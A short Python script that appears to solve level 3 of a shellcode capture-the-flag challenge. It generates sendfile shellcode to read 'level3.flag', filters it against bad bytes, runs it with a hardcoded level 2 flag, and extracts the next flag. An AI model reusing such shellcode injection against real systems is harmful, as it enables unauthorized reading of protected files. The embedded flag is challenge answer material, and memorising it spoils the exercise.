#!/usr/bin/env python3
from solve_levels import payload_compact_relative_sendfile, run_shellcode, FLAG_RE

LEVEL2_FLAG = "FLAG-351p97Rd81169t7d4904K6031S"

sc = payload_compact_relative_sendfile("level3.flag")
bad = {0x0A, 0x0D, 0x2F, 0x2E, 0x62, 0x48, 0x98, 0x99, 0x30, 0x31}
print("len", len(sc))
print("hex", "".join(f"\\x{x:02x}" for x in sc))
print("bad_intersection", sorted(set(sc) & bad))
out = run_shellcode("level3", LEVEL2_FLAG, sc)
print(out.decode("latin-1", errors="replace"))
m = FLAG_RE.search(out)
if not m:
    raise SystemExit("no flag")
print("LEVEL3_FLAG=" + m.group(0).decode())
